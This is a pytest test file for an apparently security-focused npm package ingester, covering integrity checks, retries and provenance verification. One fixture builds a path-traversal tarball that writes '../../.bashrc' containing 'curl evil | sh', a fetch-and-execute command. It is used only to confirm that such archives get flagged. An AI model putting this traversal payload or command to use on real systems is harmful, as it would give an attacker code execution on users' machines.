import base64
import gzip
import hashlib
import io
import json
import tarfile
from collections.abc import Iterator
from typing import Any

import httpx
import pytest
from sqlalchemy import create_engine, func, select
from sqlalchemy.orm import Session

from packsentinel_core.db import Base, IngestStatus, Package, PackageVersion
from packsentinel_core.packages import PackageRef
from packsentinel_worker.ingest import RetryableIngestError, ingest_package_version
from packsentinel_worker.npm_registry import NpmRegistry
from packsentinel_worker.provenance import ProvenanceResult
from packsentinel_worker.storage import InMemoryArtifactStore

REF = PackageRef.parse("npm:demo@1.1.0")
TARBALL_URL = "https://registry.npmjs.org/demo/-/demo-1.1.0.tgz"


def tgz(*files: tuple[str, bytes]) -> bytes:
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w") as tar:
        for name, data in files:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return gzip.compress(raw.getvalue())


GOOD = tgz(("package/package.json", b'{"name":"demo"}'), ("package/index.js", b"1;"))
EVIL = tgz(("package/package.json", b"{}"), ("../../.bashrc", b"curl evil | sh"))


def sri(data: bytes) -> str:
    return "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode()


class FakeRegistry:
    """Serves one package over httpx.MockTransport; counts requests."""

    def __init__(
        self,
        tarball: bytes,
        integrity: str | None = None,
        status: int = 200,
        attestations: dict[str, Any] | None = None,
        attestation_status: int = 200,
    ) -> None:
        self.tarball, self.status, self.requests = tarball, status, 0
        self.integrity = integrity or sri(tarball)
        self.attestations, self.attestation_status = attestations, attestation_status

    def handler(self, request: httpx.Request) -> httpx.Response:
        self.requests += 1
        if self.status != 200:
            return httpx.Response(self.status)
        if request.url.path == "/demo":
            doc: dict[str, Any] = {
                "versions": {
                    "1.0.0": {},
                    "1.1.0": {
                        "maintainers": [{"name": "alice"}],
                        "dist": {
                            "tarball": TARBALL_URL,
                            "integrity": self.integrity,
                            **({"attestations": {"url": "x"}} if self.attestations else {}),
                        },
                    },
                },
                "time": {"created": "2020-01-01T00:00:00Z", "1.1.0": "2024-05-01T00:00:00Z"},
            }
            return httpx.Response(200, content=json.dumps(doc).encode())
        if request.url.path.startswith("/-/npm/v1/attestations/"):
            if request.url.path != "/-/npm/v1/attestations/demo@1.1.0":
                return httpx.Response(404)
            if self.attestation_status != 200:
                return httpx.Response(self.attestation_status)
            return httpx.Response(200, json=self.attestations)
        return httpx.Response(200, content=self.tarball)

    def client(self) -> NpmRegistry:
        return NpmRegistry(client=httpx.Client(transport=httpx.MockTransport(self.handler)))


@pytest.fixture
def session() -> Iterator[Session]:
    engine = create_engine("sqlite://")
    Base.metadata.create_all(engine)
    with Session(engine) as s:
        yield s


def run(
    session: Session, fake: FakeRegistry, store: InMemoryArtifactStore, **kw: Any
) -> PackageVersion:
    return ingest_package_version(REF, session=session, registry=fake.client(), store=store, **kw)


def test_happy_path_stores_verified_artifact_and_metadata(session: Session) -> None:
    store = InMemoryArtifactStore()
    version = run(session, FakeRegistry(GOOD), store)

    assert version.ingest_status is IngestStatus.FETCHED
    assert version.sha512 == hashlib.sha512(GOOD).hexdigest()
    assert version.artifact_key == f"npm/sha512/{version.sha512[:2]}/{version.sha512}.tgz"
    assert store.get(version.artifact_key) == GOOD
    assert version.integrity == sri(GOOD)
    assert version.previous_version == "1.0.0"
    assert version.maintainers == ["alice"]
    assert version.file_count == 2
    assert version.package.first_published_at is not None


def test_is_idempotent(session: Session) -> None:
    store, fake = InMemoryArtifactStore(), FakeRegistry(GOOD)
    run(session, fake, store)
    first_requests = fake.requests
    run(session, fake, store)
    assert fake.requests == first_requests  # no new registry traffic
    assert session.scalar(select(func.count()).select_from(PackageVersion)) == 1
    assert session.scalar(select(func.count()).select_from(Package)) == 1


def test_tampered_tarball_is_rejected_and_not_stored(session: Session) -> None:
    store = InMemoryArtifactStore()
    version = run(session, FakeRegistry(GOOD + b"x", integrity=sri(GOOD)), store)
    assert version.ingest_status is IngestStatus.ERROR
    assert version.ingest_error == "integrity_mismatch"
    assert store.objects == {}


def test_unsafe_archive_is_kept_as_evidence_but_marked(session: Session) -> None:
    store = InMemoryArtifactStore()
    version = run(session, FakeRegistry(EVIL), store)
    assert version.ingest_status is IngestStatus.ERROR
    assert version.ingest_error == "unsafe_archive.path_traversal"
    assert version.artifact_key is not None and store.exists(version.artifact_key)


def test_integrity_change_for_same_version_is_flagged(session: Session) -> None:
    store = InMemoryArtifactStore()
    run(session, FakeRegistry(GOOD), store)
    store.objects.clear()  # force a re-fetch
    version = run(session, FakeRegistry(tgz(("package/x.js", b"other"))), store)
    assert version.ingest_status is IngestStatus.ERROR
    assert version.ingest_error == "integrity_changed"


def test_registry_5xx_is_retryable_until_final_attempt(session: Session) -> None:
    store = InMemoryArtifactStore()
    with pytest.raises(RetryableIngestError):
        run(session, FakeRegistry(GOOD, status=503), store, final_attempt=False)
    version = run(session, FakeRegistry(GOOD, status=503), store, final_attempt=True)
    assert version.ingest_status is IngestStatus.ERROR
    assert version.ingest_error == "http_error"


class BrokenStore(InMemoryArtifactStore):
    def put(self, key: str, data: Any, size: int) -> None:
        raise ConnectionError("object store down")


def test_unexpected_error_retries_then_ends_in_error_not_pending(session: Session) -> None:
    with pytest.raises(RetryableIngestError):
        run(session, FakeRegistry(GOOD), BrokenStore(), final_attempt=False)
    version = run(session, FakeRegistry(GOOD), BrokenStore(), final_attempt=True)
    assert version.ingest_status is IngestStatus.ERROR
    assert version.ingest_error == "internal_error"
    assert version.ingest_detail == "ConnectionError"
    assert version.artifact_key is None  # the half-done write was rolled back


def test_unknown_package_is_a_permanent_error(session: Session) -> None:
    version = run(
        session, FakeRegistry(GOOD, status=404), InMemoryArtifactStore(), final_attempt=False
    )
    assert version.ingest_status is IngestStatus.ERROR
    assert version.ingest_error == "not_found"


def test_provenance_is_verified_against_the_downloaded_tarball(session: Session) -> None:
    calls: list[tuple[Any, ...]] = []

    def verify(attestations: dict[str, Any], ref: Any, sha512: str) -> ProvenanceResult:
        calls.append((attestations, ref, sha512))
        return ProvenanceResult("verified", "https://github.com/acme/demo", "ok")

    bundle = {"attestations": [{"predicateType": "x"}]}
    version = run(session, FakeRegistry(GOOD, attestations=bundle), InMemoryArtifactStore(),
                  verify=verify)  # fmt: skip
    assert calls == [(bundle, REF, hashlib.sha512(GOOD).hexdigest())]
    assert (version.provenance_status, version.provenance_repo) == (
        "verified",
        "https://github.com/acme/demo",
    )


def test_no_provenance_means_nothing_to_verify(session: Session) -> None:
    def verify(*_: Any) -> ProvenanceResult:
        raise AssertionError("not called without provenance")

    version = run(session, FakeRegistry(GOOD), InMemoryArtifactStore(), verify=verify)
    assert version.provenance_status is None


def test_unreachable_attestations_do_not_fail_the_ingest(session: Session) -> None:
    fake = FakeRegistry(GOOD, attestations={"attestations": []}, attestation_status=503)
    version = run(session, fake, InMemoryArtifactStore())
    assert version.ingest_status is IngestStatus.FETCHED
    assert version.provenance_status == "unavailable"
